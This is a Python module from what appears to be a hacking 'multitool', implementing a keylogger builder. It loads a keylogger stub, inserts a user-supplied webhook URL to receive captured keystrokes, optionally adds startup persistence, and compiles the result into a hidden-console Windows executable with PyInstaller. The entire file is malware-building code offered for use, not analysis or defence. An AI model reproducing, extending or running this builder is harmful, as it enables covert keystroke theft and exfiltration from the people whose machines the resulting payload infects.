#  _   _                 _ 
# | \ | |               (_)
# |  \| | __ ___   __ _  _ 
# | . ` |/ _` \ \ / /(_)| |
# | |\  | (_| |\ V /  _ | |
# |_| \_|\__,_| \_/  (_)|_|
# 
# Navi Multitool - Developed by glockinhand
# GitHub: https://github.com/glockinhand394/insomnia-multitool

import os, json, re, subprocess
from core.display import get_inpt, Theme
from core.terminal import horizontal

def build_keylogger():
    cl = Theme.get_colors()
    sp = os.path.join("modules/stub/", "keylogger_stub.txt")
    if not os.path.exists(sp):
        print(horizontal(cl["num"], "  [!] Missing keylogger_stub.txt"))
        return
    try:
        with open(sp, 'r', encoding='utf-8') as f:
            stub = f.read()
    except:
        print(horizontal(cl["num"], "  [!] Error reading stub."))
        return
    print(horizontal(cl["head"], "  [ INSOMNIA KEYLOGGER BUILDER ]\n"))
    hook = get_inpt("webhook url:")
    if not hook: return
    startup = get_inpt("add to startup? (y/n):").lower() == 'y'
    stub = stub.replace("{{WEBHOOK}}", hook)
    stub = stub.replace("{{STARTUP}}", "True" if startup else "False")
    if not os.path.exists('output'): os.mkdir('output')
    out_name = "Insomnia_Logger.py"
    out_path = os.path.join('output', out_name)
    
    with open(out_path, 'w', encoding='utf-8') as f:
        f.write(stub)
    print(horizontal(cl["head"], f"\n  [+] Built: {out_path}"))
    if get_inpt("compile to exe? (y/n):").lower() == 'y':
        print(horizontal(cl["num"], "  [!] Compiling with PyInstaller..."))
        try:
            subprocess.run(f"pyinstaller --onefile --noconsole --distpath ./output --name Insomnia_Logger {out_path}", shell=True)
            print(horizontal(cl["head"], "  [+] Compiled: output/Insomnia_Logger.exe"))
        except Exception as e:
            print(horizontal(cl["num"], f"  [!] Build Error: {e}"))

    subprocess.run(['explorer', os.path.abspath('output')])
